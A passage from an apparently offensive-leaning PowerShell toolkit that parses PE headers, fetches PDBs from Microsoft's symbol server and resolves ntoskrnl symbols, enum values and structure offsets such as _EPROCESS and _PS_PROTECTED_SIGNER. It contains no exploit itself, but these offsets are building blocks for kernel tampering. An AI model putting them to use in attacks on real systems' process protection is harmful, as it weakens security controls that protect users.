        $NtHeader32 = [Marshal]::PtrToStructure($PointerNtHeader, [Type] [PE+_IMAGE_NT_HEADERS32])
        $Architecture = $NtHeader32.FileHeader.Machine.ToString()
        $PEStruct = @{}

        if ($Architecture -eq 'AMD64') {
            $PEStruct['NT_HEADER'] = [PE+_IMAGE_NT_HEADERS64]
        } elseif ($Architecture -eq 'I386') {
            $PEStruct['NT_HEADER'] = [PE+_IMAGE_NT_HEADERS32]
        } else {
            Write-Error "Unsupported architecture: $Architecture"
            return $null
        }

        $NtHeader = [Marshal]::PtrToStructure($PointerNtHeader, [Type] $PEStruct['NT_HEADER'])
        $NumSections = $NtHeader.FileHeader.NumberOfSections

        $PointerSectionHeader = [IntPtr] ($PointerNtHeader.ToInt64() + [Marshal]::SizeOf([Type] $PEStruct['NT_HEADER']))
        $SectionHeaders = New-Object PSObject[]($NumSections)
        for ($i = 0; $i -lt $NumSections; $i++) {
            $SectionHeaders[$i] = [Marshal]::PtrToStructure(
                [IntPtr]($PointerSectionHeader.ToInt64() + ($i * [Marshal]::SizeOf([Type] [PE+_IMAGE_SECTION_HEADER]))),
                [Type] [PE+_IMAGE_SECTION_HEADER]
            )
        }

        if ($NtHeader.OptionalHeader.DataDirectory[0].VirtualAddress -eq 0) {
            Write-Error "Module does not contain any exports."
            return $null
        }

        $ExportDirRVA    = $NtHeader.OptionalHeader.DataDirectory[0].VirtualAddress
        $ExportDirOffset = Convert-RVAToFileOffset -Rva $ExportDirRVA -SectionHeaders $SectionHeaders
        $ExportDirectory = [Marshal]::PtrToStructure(
            [IntPtr]($PEBaseAddr.ToInt64() + $ExportDirOffset),
            [Type] [PE+_IMAGE_EXPORT_DIRECTORY]
        )

        $AddressOfNamesOffset        = Convert-RVAToFileOffset -Rva $ExportDirectory.AddressOfNames        -SectionHeaders $SectionHeaders
        $AddressOfNameOrdinalsOffset = Convert-RVAToFileOffset -Rva $ExportDirectory.AddressOfNameOrdinals -SectionHeaders $SectionHeaders
        $AddressOfFunctionsOffset    = Convert-RVAToFileOffset -Rva $ExportDirectory.AddressOfFunctions    -SectionHeaders $SectionHeaders

        for ($i = 0; $i -lt $ExportDirectory.NumberOfNames; $i++) {
            $nameRVA = [Marshal]::ReadInt32([IntPtr]($PEBaseAddr.ToInt64() + $AddressOfNamesOffset + ($i * 4)))
            $funcNameOffset = Convert-RVAToFileOffset -Rva $nameRVA -SectionHeaders $SectionHeaders
            $funcName = [Marshal]::PtrToStringAnsi([IntPtr]($PEBaseAddr.ToInt64() + $funcNameOffset))

            if ($funcName -eq $FunctionName) {
                $ordinal = [Marshal]::ReadInt16([IntPtr]($PEBaseAddr.ToInt64() + $AddressOfNameOrdinalsOffset + ($i * 2)))
                $funcRVA = [Marshal]::ReadInt32([IntPtr]($PEBaseAddr.ToInt64() + $AddressOfFunctionsOffset + ($ordinal * 4)))

                if ($funcRVA -ge $ExportDirRVA -and $funcRVA -lt ($ExportDirRVA + $NtHeader.OptionalHeader.DataDirectory[0].Size)) {
                    Write-Error "Function '$FunctionName' is a forwarded export and cannot be read."
                    return $null
                }

                $funcFileOffset = Convert-RVAToFileOffset -Rva $funcRVA -SectionHeaders $SectionHeaders
                if ($funcFileOffset -ge $FileByteArray.Length) {
                    Write-Error "Function RVA points outside the file."
                    return $null
                }

                $bytesAvailable = $FileByteArray.Length - $funcFileOffset
                if ($BytesToRead -gt $bytesAvailable) {
                    $BytesToRead = $bytesAvailable
                    Write-Warning "Reading to end of file ($BytesToRead bytes)."
                }

                $funcBytes = $FileByteArray[$funcFileOffset..($funcFileOffset + $BytesToRead - 1)]
                return [PSCustomObject]@{
                    Name       = $FunctionName
                    RVA        = $funcRVA
                    FileOffset = $funcFileOffset
                    Bytes      = $funcBytes
                    StaticBase = "0x{0:X}" -f $NtHeader.OptionalHeader.ImageBase
                }
            }
        }

        Write-Error "Function '$FunctionName' not found in DLL."
        return $null
    } finally {
        $Handle.Free()
    }
}
function Resolve-SymbolRva {
    param (
        [string]  $BinaryPath     = "C:\Windows\System32\ntoskrnl.exe",
        [string[]]$FunctionName   = @("MiAllocateVirtualMemory"),
        [string]  $DownloadFolder = "C:\Symbols"
    )

    # Phase 1: Parse PE headers using [PE] structs
    $bytes  = [System.IO.File]::ReadAllBytes($BinaryPath)
    $pinned = [GCHandle]::Alloc($bytes, [GCHandleType]::Pinned)

    try {
        $pBase = $pinned.AddrOfPinnedObject()

        $DOS = [Marshal]::PtrToStructure($pBase, [Type][PE+_IMAGE_DOS_HEADER])
        $NT  = [Marshal]::PtrToStructure(
            [IntPtr]($pBase.ToInt64() + $DOS.e_lfanew),
            [Type][PE+_IMAGE_NT_HEADERS64]
        )

        $ImageBase    = $NT.OptionalHeader.ImageBase
        $debugDirRVA  = $NT.OptionalHeader.DataDirectory[6].VirtualAddress
        $debugDirSize = $NT.OptionalHeader.DataDirectory[6].Size

        if ($debugDirRVA -eq 0) { throw "No debug directory in PE." }

        # Build sections array + RVA-to-offset converter
        $secBase  = $pBase.ToInt64() + $DOS.e_lfanew + [Marshal]::SizeOf([Type][PE+_IMAGE_NT_HEADERS64])
        $secSize  = [Marshal]::SizeOf([Type][PE+_IMAGE_SECTION_HEADER])
        $Sections = @(0..($NT.FileHeader.NumberOfSections - 1) | % {
            [Marshal]::PtrToStructure([IntPtr]($secBase + ($_ * $secSize)), [Type][PE+_IMAGE_SECTION_HEADER])
        })

        $RvaToOffset = {
            param([uint32]$Rva)
            foreach ($s in $Sections) {
                if ($Rva -ge $s.VirtualAddress -and $Rva -lt ($s.VirtualAddress + $s.SizeOfRawData)) {
                    return $Rva - $s.VirtualAddress + $s.PointerToRawData
                }
            }
            throw "RVA 0x$($Rva.ToString('X')) not found in any section."
        }

        # Walk debug directory entries looking for IMAGE_DEBUG_TYPE_CODEVIEW (2)
        $debugDirFileOffset = & $RvaToOffset $debugDirRVA

        $pdbName = $null
        $pdbGuid = $null
        $pdbAge  = 0
        $dbgEntrySize = [Marshal]::SizeOf([Type][PE+_IMAGE_DEBUG_DIRECTORY])
        $numEntries   = [int]($debugDirSize / $dbgEntrySize)

        for ($i = 0; $i -lt $numEntries; $i++) {
            $dbg = [Marshal]::PtrToStructure(
                [IntPtr]($pBase.ToInt64() + $debugDirFileOffset + ($i * $dbgEntrySize)),
                [Type][PE+_IMAGE_DEBUG_DIRECTORY]
            )

            if ($dbg.Type -ne 2) { continue }  # Not CodeView

            # Read RSDS signature at PointerToRawData
            $pRsds = [IntPtr]($pBase.ToInt64() + $dbg.PointerToRawData)
            $sig = [Marshal]::PtrToStringAnsi($pRsds, 4)

            if ($sig -ne 'RSDS') { continue }

            # RSDS layout: 4-byte sig | 16-byte GUID | 4-byte Age | null-terminated PDB name
            $guidBytes = [byte[]]::new(16)
            [Marshal]::Copy([IntPtr]($pRsds.ToInt64() + 4), $guidBytes, 0, 16)
            $pdbGuid = (New-Object Guid (, $guidBytes)).ToString("N").ToUpper()
            $pdbAge  = [uint32][Marshal]::ReadInt32($pRsds, 20)

            $pdbName = Split-Path ([Marshal]::PtrToStringAnsi([IntPtr]($pRsds.ToInt64() + 24))) -Leaf
            break
        }

        if (-not $pdbName) { throw "RSDS CodeView record not found in debug directory." }

    } finally {
        $pinned.Free()
    }

    # Phase 2: Download PDB if missing
    $destination = Join-Path $DownloadFolder "$pdbName\$pdbGuid$pdbAge\$pdbName"
    if (-not (Test-Path $destination)) {
        Write-Warning "PDB missing locally. Downloading..."
        New-Item -ItemType Directory -Path (Split-Path $destination) -Force | Out-Null
        $url = "https://msdl.microsoft.com/download/symbols/$pdbName/$pdbGuid$pdbAge/$pdbName"
        Invoke-WebRequest -Uri $url -OutFile $destination -UserAgent "Microsoft-Symbol-Server/10.0.0.0"
    }

    # Phase 3: Resolve symbols via dbghelp
    $hPseudo = [IntPtr]::new(0xDEAD0000 + (Get-Random -Max 0xFFFF))

    $SIZEOF_SYMBOL_INFO = 88    # sizeof(SYMBOL_INFO) without Name buffer
    $MAX_SYM_NAME       = 2000  # max symbol name length
    $BufferSize          = $SIZEOF_SYMBOL_INFO + $MAX_SYM_NAME

    $PdbDir = Split-Path $destination
    [void]$KHNtApi::SymInitialize($hPseudo, $PdbDir, $false)

    try {
        $modBase = $KHNtApi::SymLoadModuleEx(
            $hPseudo, [IntPtr]::Zero, $destination, $null,
            $ImageBase, [uint32]0, [IntPtr]::Zero, [uint32]0
        )
        if ($modBase -eq 0) { throw "Failed to load module in dbghelp." }

        $pSymbolInfo = Set-IntPtr -Size $BufferSize -InitialValue $SIZEOF_SYMBOL_INFO
        [Marshal]::WriteInt32($pSymbolInfo, 76, $MAX_SYM_NAME)  # MaxNameLen offset

        $results = @{}

        foreach ($name in $FunctionName) {
            $matched = $KHNtApi::SymFromName($hPseudo, $name, $pSymbolInfo)
            if ($matched) {
                $raw  = [Marshal]::ReadInt64($pSymbolInfo, 56)
                $addr = [BitConverter]::ToUInt64([BitConverter]::GetBytes($raw), 0)
                $results[$name] = [int64]($addr - [uint64]$ImageBase)
            } else {
                Write-Warning "Symbol not found: $name"
                $results[$name] = $null
            }
        }

        Release-IntPtr -handle $pSymbolInfo -Method HGlobal

    } finally {
        [void]$KHNtApi::SymCleanup($hPseudo)
    }

    # Return
    if ($FunctionName.Count -eq 1) {
        $val = $results[$FunctionName[0]]
        if ($null -eq $val) { throw "Function '$($FunctionName[0])' not found." }
        return $val
    }

    return $results
}
function Resolve-SymbolName {
    param (
        [string]  $BinaryPath     = "C:\Windows\System32\ntoskrnl.exe",
        [long[]]  $Rva            = @(0x94C5C0),
        [string]  $DownloadFolder = "C:\Symbols"
    )

    # Phase 1: Parse PE headers using [PE] structs
    $bytes  = [System.IO.File]::ReadAllBytes($BinaryPath)
    $pinned = [GCHandle]::Alloc($bytes, [GCHandleType]::Pinned)

    try {
        $pBase = $pinned.AddrOfPinnedObject()

        $DOS = [Marshal]::PtrToStructure($pBase, [Type][PE+_IMAGE_DOS_HEADER])
        $NT  = [Marshal]::PtrToStructure(
            [IntPtr]($pBase.ToInt64() + $DOS.e_lfanew),
            [Type][PE+_IMAGE_NT_HEADERS64]
        )

        $ImageBase    = $NT.OptionalHeader.ImageBase
        $SizeOfImage  = $NT.OptionalHeader.SizeOfImage
        $debugDirRVA  = $NT.OptionalHeader.DataDirectory[6].VirtualAddress
        $debugDirSize = $NT.OptionalHeader.DataDirectory[6].Size

        if ($debugDirRVA -eq 0) { throw "No debug directory in PE." }

        # Build sections array + RVA-to-offset converter
        $secBase  = $pBase.ToInt64() + $DOS.e_lfanew + [Marshal]::SizeOf([Type][PE+_IMAGE_NT_HEADERS64])
        $secSize  = [Marshal]::SizeOf([Type][PE+_IMAGE_SECTION_HEADER])
        $Sections = @(0..($NT.FileHeader.NumberOfSections - 1) | % {
            [Marshal]::PtrToStructure([IntPtr]($secBase + ($_ * $secSize)), [Type][PE+_IMAGE_SECTION_HEADER])
        })

        $RvaToOffset = {
            param([uint32]$Rva)
            foreach ($s in $Sections) {
                if ($Rva -ge $s.VirtualAddress -and $Rva -lt ($s.VirtualAddress + $s.SizeOfRawData)) {
                    return $Rva - $s.VirtualAddress + $s.PointerToRawData
                }
            }
            throw "RVA 0x$($Rva.ToString('X')) not found in any section."
        }

        # Walk debug directory entries looking for IMAGE_DEBUG_TYPE_CODEVIEW (2)
        $debugDirFileOffset = & $RvaToOffset $debugDirRVA

        $pdbName = $null
        $pdbGuid = $null
        $pdbAge  = 0
        $dbgEntrySize = [Marshal]::SizeOf([Type][PE+_IMAGE_DEBUG_DIRECTORY])
        $numEntries   = [int]($debugDirSize / $dbgEntrySize)

        for ($i = 0; $i -lt $numEntries; $i++) {
            $dbg = [Marshal]::PtrToStructure(
                [IntPtr]($pBase.ToInt64() + $debugDirFileOffset + ($i * $dbgEntrySize)),
                [Type][PE+_IMAGE_DEBUG_DIRECTORY]
            )

            if ($dbg.Type -ne 2) { continue }  # Not CodeView

            # Read RSDS signature at PointerToRawData
            $pRsds = [IntPtr]($pBase.ToInt64() + $dbg.PointerToRawData)
            $sig = [Marshal]::PtrToStringAnsi($pRsds, 4)

            if ($sig -ne 'RSDS') { continue }

            # RSDS layout: 4-byte sig | 16-byte GUID | 4-byte Age | null-terminated PDB name
            $guidBytes = [byte[]]::new(16)
            [Marshal]::Copy([IntPtr]($pRsds.ToInt64() + 4), $guidBytes, 0, 16)
            $pdbGuid = (New-Object Guid (, $guidBytes)).ToString("N").ToUpper()
            $pdbAge  = [uint32][Marshal]::ReadInt32($pRsds, 20)

            $pdbName = Split-Path ([Marshal]::PtrToStringAnsi([IntPtr]($pRsds.ToInt64() + 24))) -Leaf
            break
        }

        if (-not $pdbName) { throw "RSDS CodeView record not found in debug directory." }

    } finally {
        $pinned.Free()
    }

    # Phase 2: Download PDB if missing
    $destination = Join-Path $DownloadFolder "$pdbName\$pdbGuid$pdbAge\$pdbName"
    if (-not (Test-Path $destination)) {
        Write-Warning "PDB missing locally. Downloading..."
        New-Item -ItemType Directory -Path (Split-Path $destination) -Force | Out-Null
        $url = "https://msdl.microsoft.com/download/symbols/$pdbName/$pdbGuid$pdbAge/$pdbName"
        Invoke-WebRequest -Uri $url -OutFile $destination -UserAgent "Microsoft-Symbol-Server/10.0.0.0"
    }

    # Phase 3: Resolve RVA to Name via SymFromAddr
    $hPseudo = [IntPtr]::new(0xDEAD0000 + (Get-Random -Max 0xFFFF))

    $SIZEOF_SYMBOL_INFO = 88    # sizeof(SYMBOL_INFOW) without Name buffer
    $MAX_SYM_NAME       = 2000  # max symbol name length (in wchars)
    $BufferSize          = $SIZEOF_SYMBOL_INFO + ($MAX_SYM_NAME * 2)  # wide chars = 2 bytes each

    $PdbDir = Split-Path $destination
    [void]$KHNtApi::SymInitialize($hPseudo, $PdbDir, $false)

    try {
        $modBase = $KHNtApi::SymLoadModuleEx(
            $hPseudo, [IntPtr]::Zero, $destination, $null,
            $ImageBase, $SizeOfImage, [IntPtr]::Zero, [uint32]0
        )
        if ($modBase -eq 0) { throw "Failed to load module in dbghelp." }

        $pSymbolInfo = Set-IntPtr -Size $BufferSize -InitialValue $SIZEOF_SYMBOL_INFO
        [Marshal]::WriteInt32($pSymbolInfo, 80, $MAX_SYM_NAME)  # MaxNameLen at offset 0x50

        $results = @{}

        foreach ($r in $Rva) {
            # Convert RVA to absolute VA (ImageBase + RVA)
            [uint64]$absAddr = [uint64]$ImageBase + [uint64]$r

            # Reset SizeOfStruct + MaxNameLen for each call
            [Marshal]::WriteInt32($pSymbolInfo, 0, $SIZEOF_SYMBOL_INFO)
            [Marshal]::WriteInt32($pSymbolInfo, 80, $MAX_SYM_NAME)

            [uint64]$displacement = 0
            $matched = $KHNtApi::SymFromAddr($hPseudo, $absAddr, [ref]$displacement, $pSymbolInfo)

            if ($matched) {
                # Read NameLen at offset 0x4C (76) - in wchars for W version
                $nameLen = [Marshal]::ReadInt32($pSymbolInfo, 76)
                # Name starts at offset 0x54 (84) - UTF-16 since .NET calls SymFromAddrW
                $name = [Marshal]::PtrToStringUni([IntPtr]($pSymbolInfo.ToInt64() + 84), $nameLen)

                $results["0x$($r.ToString('X'))"] = [PSCustomObject]@{
                    RVA          = "0x$($r.ToString('X'))"
                    Name         = $name
                    Displacement = $displacement
                }
            } else {
                Write-Warning "No symbol found at RVA 0x$($r.ToString('X'))"
                $results["0x$($r.ToString('X'))"] = $null
            }
        }

        Release-IntPtr -handle $pSymbolInfo -Method HGlobal

    } finally {
        [void]$KHNtApi::SymCleanup($hPseudo)
    }

    # Return
    if ($Rva.Count -eq 1) {
        $key = "0x$($Rva[0].ToString('X'))"
        $val = $results[$key]
        if ($null -eq $val) { throw "No symbol at RVA $key" }
        return $val
    }

    return $results
}
function Resolve-EnumInfo {
    param (
        [string]  $BinaryPath     = "C:\Windows\System32\ntoskrnl.exe",
        [string[]]$TypeName       = @("_PS_PROTECTED_SIGNER"),
        [string]  $DownloadFolder = "C:\Symbols",
        [switch]  $NoLog
    )

    # -- Phase 1: Parse PE headers --
    $bytes  = [System.IO.File]::ReadAllBytes($BinaryPath)
    $pinned = [GCHandle]::Alloc($bytes, [GCHandleType]::Pinned)

    try {
        $pBase = $pinned.AddrOfPinnedObject()

        $DOS = [Marshal]::PtrToStructure($pBase, [Type][PE+_IMAGE_DOS_HEADER])
        $NT  = [Marshal]::PtrToStructure(
            [IntPtr]($pBase.ToInt64() + $DOS.e_lfanew),
            [Type][PE+_IMAGE_NT_HEADERS64]
        )

        $ImageBase    = $NT.OptionalHeader.ImageBase
        $SizeOfImage  = $NT.OptionalHeader.SizeOfImage
        $debugDirRVA  = $NT.OptionalHeader.DataDirectory[6].VirtualAddress
        $debugDirSize = $NT.OptionalHeader.DataDirectory[6].Size

        if ($debugDirRVA -eq 0) { throw "No debug directory in PE." }

        # Build sections array + RVA-to-offset converter
        $secBase  = $pBase.ToInt64() + $DOS.e_lfanew + [Marshal]::SizeOf([Type][PE+_IMAGE_NT_HEADERS64])
        $secSize  = [Marshal]::SizeOf([Type][PE+_IMAGE_SECTION_HEADER])
        $Sections = @(0..($NT.FileHeader.NumberOfSections - 1) | % {
            [Marshal]::PtrToStructure([IntPtr]($secBase + ($_ * $secSize)), [Type][PE+_IMAGE_SECTION_HEADER])
        })

        $RvaToOffset = {
            param([uint32]$Rva)
            foreach ($s in $Sections) {
                if ($Rva -ge $s.VirtualAddress -and $Rva -lt ($s.VirtualAddress + $s.SizeOfRawData)) {
                    return $Rva - $s.VirtualAddress + $s.PointerToRawData
                }
            }
            throw "RVA 0x$($Rva.ToString('X')) not found in any section."
        }

        # Walk debug directory for IMAGE_DEBUG_TYPE_CODEVIEW (2)
        $debugDirFileOffset = & $RvaToOffset $debugDirRVA

        $pdbName = $null
        $pdbGuid = $null
        $pdbAge  = 0
        $dbgEntrySize = [Marshal]::SizeOf([Type][PE+_IMAGE_DEBUG_DIRECTORY])
        $numEntries   = [int]($debugDirSize / $dbgEntrySize)

        for ($i = 0; $i -lt $numEntries; $i++) {
            $dbg = [Marshal]::PtrToStructure(
                [IntPtr]($pBase.ToInt64() + $debugDirFileOffset + ($i * $dbgEntrySize)),
                [Type][PE+_IMAGE_DEBUG_DIRECTORY]
            )

            if ($dbg.Type -ne 2) { continue }

            $pRsds = [IntPtr]($pBase.ToInt64() + $dbg.PointerToRawData)
            $sig = [Marshal]::PtrToStringAnsi($pRsds, 4)

            if ($sig -ne 'RSDS') { continue }

            $guidBytes = [byte[]]::new(16)
            [Marshal]::Copy([IntPtr]($pRsds.ToInt64() + 4), $guidBytes, 0, 16)
            $pdbGuid = (New-Object Guid (, $guidBytes)).ToString("N").ToUpper()
            $pdbAge  = [uint32][Marshal]::ReadInt32($pRsds, 20)

            $pdbName = Split-Path ([Marshal]::PtrToStringAnsi([IntPtr]($pRsds.ToInt64() + 24))) -Leaf
            break
        }

        if (-not $pdbName) { throw "RSDS CodeView record not found in debug directory." }

    } finally {
        $pinned.Free()
    }

    # -- Phase 2: Download PDB if missing --
    $destination = Join-Path $DownloadFolder "$pdbName\$pdbGuid$pdbAge\$pdbName"
    if (-not (Test-Path $destination)) {
        if (!$NoLog.IsPresent) {
            Write-Warning "PDB missing locally. Downloading..."
        }
        New-Item -ItemType Directory -Path (Split-Path $destination) -Force | Out-Null
        $url = "https://msdl.microsoft.com/download/symbols/$pdbName/$pdbGuid$pdbAge/$pdbName"
        Invoke-WebRequest -Uri $url -OutFile $destination -UserAgent "Microsoft-Symbol-Server/10.0.0.0"
    }

    # -- Phase 3: Resolve enum info via dbghelp --
    $hPseudo = [IntPtr]::new(0xDEAD0000 + (Get-Random -Max 0xFFFF))

    $SIZEOF_SYMBOL_INFO = 88
    $MAX_SYM_NAME       = 2000
    $BufferSize         = $SIZEOF_SYMBOL_INFO + ($MAX_SYM_NAME * 2)

    $PdbDir = Split-Path $destination
    [void]$KHNtApi::SymInitialize($hPseudo, $PdbDir, $false)

    try {
        $modBase = $KHNtApi::SymLoadModuleEx(
            $hPseudo, [IntPtr]::Zero, $destination, $null,
            $ImageBase, $SizeOfImage, [IntPtr]::Zero, [uint32]0
        )
        if ($modBase -eq 0) { throw "Failed to load module in dbghelp." }

        # -- IMAGEHLP_SYMBOL_TYPE_INFO constants --
        $TI_GET_SYMTAG        = [uint32]0
        $TI_GET_SYMNAME       = [uint32]1
        $TI_GET_LENGTH        = [uint32]2
        $TI_GET_TYPE          = [uint32]3
        $TI_FINDCHILDREN      = [uint32]7
        $TI_GET_VALUE         = [uint32]11
        $TI_GET_CHILDRENCOUNT = [uint32]13

        # -- SymTag constants --
        $SymTagEnum    = 12
        $SymTagTypedef = 17

        # -- Helper: read a DWORD via SymGetTypeInfo --
        function Get-TypeInfoDword {
            param([uint64]$mod, [uint32]$typeId, [uint32]$what)
            $p = [Marshal]::AllocHGlobal(4)
            try {
                if ($KHNtApi::SymGetTypeInfo($hPseudo, $mod, $typeId, $what, $p)) {
                    return [uint32][Marshal]::ReadInt32($p)
                }
                return $null
            } finally { [Marshal]::FreeHGlobal($p) }
        }

        # -- Helper: read a ULONG64 via SymGetTypeInfo --
        function Get-TypeInfoQword {
            param([uint64]$mod, [uint32]$typeId, [uint32]$what)
            $p = [Marshal]::AllocHGlobal(8)
            try {
                if ($KHNtApi::SymGetTypeInfo($hPseudo, $mod, $typeId, $what, $p)) {
                    return [uint64][BitConverter]::ToUInt64([BitConverter]::GetBytes([Marshal]::ReadInt64($p)), 0)
                }
                return $null
            } finally { [Marshal]::FreeHGlobal($p) }
        }

        # -- Helper: read a type name (WCHAR*) via TI_GET_SYMNAME --
        function Get-TypeInfoName {
            param([uint64]$mod, [uint32]$typeId)
            $pp = [Marshal]::AllocHGlobal([IntPtr]::Size)
            try {
                if ($KHNtApi::SymGetTypeInfo($hPseudo, $mod, $typeId, $TI_GET_SYMNAME, $pp)) {
                    $namePtr = [Marshal]::ReadIntPtr($pp)
                    $name    = [Marshal]::PtrToStringUni($namePtr)
                    [Marshal]::FreeHGlobal($namePtr)
                    return $name
                }
                return $null
            } finally { [Marshal]::FreeHGlobal($pp) }
        }

        # -- Helper: read enum member constant value (VARIANT) --
        function Get-TypeInfoEnumValue {
            param([uint64]$mod, [uint32]$typeId)
            $p = [Marshal]::AllocHGlobal(24)
            try {
                [Marshal]::Copy(([byte[]]::new(24)), 0, $p, 24)
                if (-not $KHNtApi::SymGetTypeInfo($hPseudo, $mod, $typeId, $TI_GET_VALUE, $p)) {
                    return $null
                }

                $vt = [Marshal]::ReadInt16($p, 0)
                switch ($vt) {
                    16 { return [int64][Marshal]::ReadSByte($p, 8) }   # VT_I1
                    17 { return [uint64][Marshal]::ReadByte($p, 8) }   # VT_UI1
                    2  { return [int64][Marshal]::ReadInt16($p, 8) }   # VT_I2
                    18 { return [uint64][Marshal]::ReadUInt16($p, 8) }  # VT_UI2
                    3  { return [int64][Marshal]::ReadInt32($p, 8) }   # VT_I4
                    19 { return [uint64][Marshal]::ReadUInt32($p, 8) }  # VT_UI4
                    20 { return [Marshal]::ReadInt64($p, 8) }          # VT_I8
                    21 {
                        $buf = [byte[]]::new(8)
                        [Marshal]::Copy([IntPtr]($p.ToInt64() + 8), $buf, 0, 8)
                        return [BitConverter]::ToUInt64($buf, 0)       # VT_UI8
                    }
                    22 { return [int64][Marshal]::ReadInt32($p, 8) }   # VT_INT
                    23 { return [uint64][Marshal]::ReadUInt32($p, 8) }  # VT_UINT
                    default {
                        $obj = [Marshal]::GetObjectForNativeVariant($p)
                        if ($null -ne $obj) { return $obj }
                        return $null
                    }
                }
            } finally { [Marshal]::FreeHGlobal($p) }
        }

        # -- Allocate SYMBOL_INFO buffer --
        $pSymbolInfo = Set-IntPtr -Size $BufferSize -InitialValue $SIZEOF_SYMBOL_INFO
        [Marshal]::WriteInt32($pSymbolInfo, 80, $MAX_SYM_NAME)

        $results = @()

        foreach ($name in $TypeName) {
            $tryNames = @($name)
            if ($name.StartsWith('_')) {
                $tryNames += $name.Substring(1)
            } else {
                $tryNames += "_$name"
            }

            $found = $false

            foreach ($tryName in $tryNames) {
                [Marshal]::WriteInt32($pSymbolInfo, 0, $SIZEOF_SYMBOL_INFO)
                [Marshal]::WriteInt32($pSymbolInfo, 80, $MAX_SYM_NAME)

                if (-not $KHNtApi::SymGetTypeFromName($hPseudo, $modBase, $tryName, $pSymbolInfo)) {
                    continue
                }

                $typeIndex = [uint32][Marshal]::ReadInt32($pSymbolInfo, 4)
                $tag = Get-TypeInfoDword $modBase $typeIndex $TI_GET_SYMTAG

                # Unwrap typedef aliases to underlying enum if present
                if ($tag -eq $SymTagTypedef) {
                    $inner = Get-TypeInfoDword $modBase $typeIndex $TI_GET_TYPE
                    if ($null -ne $inner) {
                        $innerTag = Get-TypeInfoDword $modBase $inner $TI_GET_SYMTAG
                        if ($innerTag -eq $SymTagEnum) {
                            $typeIndex = $inner
                            $tag       = $innerTag
                        }
                    }
                }

                if ($tag -ne $SymTagEnum) {
                    continue
                }

                $found      = $true
                $enumName   = Get-TypeInfoName $modBase $typeIndex
                if (-not $enumName) { $enumName = $tryName }
                $enumSize   = Get-TypeInfoQword $modBase $typeIndex $TI_GET_LENGTH
                $childCount = Get-TypeInfoDword $modBase $typeIndex $TI_GET_CHILDRENCOUNT
                if ($null -eq $childCount) { $childCount = 0 }

                $fcSize = 8 + (4 * [Math]::Max($childCount, 1))
                $pFC    = [Marshal]::AllocHGlobal($fcSize)

                try {
                    [Marshal]::WriteInt32($pFC, 0, $childCount)
                    [Marshal]::WriteInt32($pFC, 4, 0)

                    if ($childCount -gt 0 -and
                        $KHNtApi::SymGetTypeInfo($hPseudo, $modBase, $typeIndex, $TI_FINDCHILDREN, $pFC)) {

                        for ($ci = 0; $ci -lt $childCount; $ci++) {
                            $childId     = [uint32][Marshal]::ReadInt32($pFC, 8 + ($ci * 4))
                            $memberName  = Get-TypeInfoName $modBase $childId
                            if (-not $memberName) { $memberName = "member_$ci" }
                            $memberValue = Get-TypeInfoEnumValue $modBase $childId
                            $hexStr      = if ($null -ne $memberValue) {
                                "0x$(([uint64][Convert]::ToUInt64($memberValue)).ToString('X'))"
                            } else { "?" }

                            $results += [PSCustomObject]@{
                                Enum  = [string]$enumName
                                Name  = [string]$memberName
                                Value = $memberValue
                                Hex   = $hexStr
                                Size  = $enumSize
                                Type  = "ENUM"
                            }
                        }
                    }
                } finally {
                    [Marshal]::FreeHGlobal($pFC)
                }

                if (!$NoLog.IsPresent) {
                    Write-Host "  $enumName  Size: $enumSize bytes  Values: $childCount" -ForegroundColor Cyan
                }

                break
            }

            if (-not $found) {
                if (!$NoLog.IsPresent) {
                    Write-Warning "Enum not found: $name  (tried: $($tryNames -join ', '))"
                }
            }
        }

        Release-IntPtr -handle $pSymbolInfo -Method HGlobal

    } finally {
        [void]$KHNtApi::SymCleanup($hPseudo)
    }

    return $results
}
function Resolve-StructInfo {
    param (
        [string]  $BinaryPath     = "C:\Windows\System32\ntoskrnl.exe",
        [string[]]$TypeName       = @("_EPROCESS"),
        [string]  $DownloadFolder = "C:\Symbols",
        [switch]$NoLog
    )

    # -- Phase 1: Parse PE headers --
    $bytes  = [System.IO.File]::ReadAllBytes($BinaryPath)
    $pinned = [GCHandle]::Alloc($bytes, [GCHandleType]::Pinned)

    try {
        $pBase = $pinned.AddrOfPinnedObject()

        $DOS = [Marshal]::PtrToStructure($pBase, [Type][PE+_IMAGE_DOS_HEADER])
        $NT  = [Marshal]::PtrToStructure(
            [IntPtr]($pBase.ToInt64() + $DOS.e_lfanew),
            [Type][PE+_IMAGE_NT_HEADERS64]
        )

        $ImageBase    = $NT.OptionalHeader.ImageBase
        $SizeOfImage  = $NT.OptionalHeader.SizeOfImage
        $debugDirRVA  = $NT.OptionalHeader.DataDirectory[6].VirtualAddress
        $debugDirSize = $NT.OptionalHeader.DataDirectory[6].Size

        if ($debugDirRVA -eq 0) { throw "No debug directory in PE." }

        # Build sections array + RVA-to-offset converter
        $secBase  = $pBase.ToInt64() + $DOS.e_lfanew + [Marshal]::SizeOf([Type][PE+_IMAGE_NT_HEADERS64])
        $secSize  = [Marshal]::SizeOf([Type][PE+_IMAGE_SECTION_HEADER])
        $Sections = @(0..($NT.FileHeader.NumberOfSections - 1) | % {
            [Marshal]::PtrToStructure([IntPtr]($secBase + ($_ * $secSize)), [Type][PE+_IMAGE_SECTION_HEADER])
        })

        $RvaToOffset = {
            param([uint32]$Rva)
            foreach ($s in $Sections) {
                if ($Rva -ge $s.VirtualAddress -and $Rva -lt ($s.VirtualAddress + $s.SizeOfRawData)) {
                    return $Rva - $s.VirtualAddress + $s.PointerToRawData
                }
            }
            throw "RVA 0x$($Rva.ToString('X')) not found in any section."
        }

        # Walk debug directory for IMAGE_DEBUG_TYPE_CODEVIEW (2)
        $debugDirFileOffset = & $RvaToOffset $debugDirRVA

        $pdbName = $null
        $pdbGuid = $null
        $pdbAge  = 0
        $dbgEntrySize = [Marshal]::SizeOf([Type][PE+_IMAGE_DEBUG_DIRECTORY])
        $numEntries   = [int]($debugDirSize / $dbgEntrySize)

        for ($i = 0; $i -lt $numEntries; $i++) {
            $dbg = [Marshal]::PtrToStructure(
                [IntPtr]($pBase.ToInt64() + $debugDirFileOffset + ($i * $dbgEntrySize)),
                [Type][PE+_IMAGE_DEBUG_DIRECTORY]
            )

            if ($dbg.Type -ne 2) { continue }

            $pRsds = [IntPtr]($pBase.ToInt64() + $dbg.PointerToRawData)
            $sig = [Marshal]::PtrToStringAnsi($pRsds, 4)

            if ($sig -ne 'RSDS') { continue }

            $guidBytes = [byte[]]::new(16)
            [Marshal]::Copy([IntPtr]($pRsds.ToInt64() + 4), $guidBytes, 0, 16)
            $pdbGuid = (New-Object Guid (, $guidBytes)).ToString("N").ToUpper()
